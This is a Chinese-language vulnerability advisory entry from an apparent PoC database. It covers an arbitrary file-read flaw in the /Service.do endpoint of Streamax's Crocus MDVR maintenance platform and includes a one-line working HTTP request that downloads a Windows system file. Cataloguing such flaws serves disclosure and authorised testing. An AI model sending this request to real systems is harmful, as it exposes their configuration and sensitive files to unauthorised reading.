---
title: 锐明 Crocus 运维平台 /Service.do 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 锐明Crocus
published: '2025-06-06'
poc: Public
language: http
source: https://gobysec.net/updates#Streamax
biupoc_url: https://poc.biu.life/ti/POXwhrWbTkhBWEqNQZlZr4P3K5KZk2oi7ECX8jKgCQU1CH7JtQPcZayq-6JepVlvTl7hRvZd3q_66GjzviU4VmZG0e1q2fPnmiQxFI7EvL-guZ7Z
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9F/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9FService.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2937741.html
- https://cn-sec.com/archives/3753883.html
- https://blog.csdn.net/qq_48368964/article/details/141138692
- https://cn-sec.com/archives/2917575.html
- https://github.com/Nriver/wy876-POC
- https://blog.csdn.net/m0_66808441/article/details/146510613
---

# 锐明 Crocus 运维平台 /Service.do 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/POXwhrWbTkhBWEqNQZlZr4P3K5KZk2oi7ECX8jKgCQU1CH7JtQPcZayq-6JepVlvTl7hRvZd3q_66GjzviU4VmZG0e1q2fPnmiQxFI7EvL-guZ7Z) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：锐明Crocus
- **收录日期**：2025-06-06
- **PoC 状态**：Public

## 描述

Crocus 是针对锐明车载MDVR在日常维护时使用的工作平台。Crocus 的 /Service.do 接口存在文件读取漏洞，攻击者可利用该漏洞获取系统的敏感信息，例如配置文件或其他重要数据，可能导致信息泄露和系统安全风险。

## PoC

```http
GET /Service.do?Action=Download&Path=C:/windows/win.ini HTTP/1.1
```

独立文件：[`pocs/2025/2025_锐明-crocus-运维平台-service-do-文件读取漏洞.http`](../../pocs/2025/2025_锐明-crocus-运维平台-service-do-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Streamax
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9F/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9FService.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2937741.html
- https://cn-sec.com/archives/3753883.html
- https://blog.csdn.net/qq_48368964/article/details/141138692
- https://cn-sec.com/archives/2917575.html
- https://github.com/Nriver/wy876-POC
- https://blog.csdn.net/m0_66808441/article/details/146510613
